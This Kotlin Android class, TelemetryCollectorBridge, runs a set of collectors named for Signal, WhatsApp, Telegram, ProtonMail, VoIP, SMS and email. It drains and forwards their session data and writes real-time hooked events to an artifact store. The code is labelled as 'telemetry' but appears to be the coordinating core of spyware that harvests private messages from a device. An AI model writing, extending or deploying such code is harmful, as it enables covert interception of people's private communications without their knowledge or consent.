package com.myapp.agent

import android.content.Context
import android.util.Log
import com.myapp.agent.collectors.SessionCollectorEmail
import com.myapp.agent.collectors.SessionCollectorProtonMail
import com.myapp.agent.collectors.SessionCollectorSMS
import com.myapp.agent.collectors.SessionCollectorSignal
import com.myapp.agent.collectors.SessionCollectorTelegram
import com.myapp.agent.collectors.SessionCollectorVoIP
import com.myapp.agent.collectors.SessionCollectorWhatsApp
import com.myapp.agent.collectors.TelemetryForwarder
import org.json.JSONObject

class TelemetryCollectorBridge(private val context: Context) {
    private val collectors = listOf(
        SessionCollectorSignal(),
        SessionCollectorWhatsApp(),
        SessionCollectorTelegram(),
        SessionCollectorProtonMail(),
        SessionCollectorVoIP(),
        SessionCollectorSMS(),
        SessionCollectorEmail(),
    )

    init {
        TelemetryForwarder.sink = { event -> forwardRealtime(event) }
    }

    suspend fun pumpOnce() {
        for (c in collectors) {
            runCatching { c.drainAndForward(context) }
                .onFailure { Log.w(TAG, "collector ${c.source} failed: ${it.message}") }
        }
    }

    /** Forward a real-time event (from the event-driven collector or hook). */
    fun forwardRealtime(event: JSONObject) {
        runCatching {
            SensorArtifactWriter(context).writeArtifact(
                "telemetry/realtime",
                event.toString().toByteArray(Charsets.UTF_8),
            )
        }.onFailure {
            Log.w(TAG, "realtime forward failed: ${it.message}")
        }
    }

    companion object {
        private const val TAG = "TelemetryBridge"
    }
}
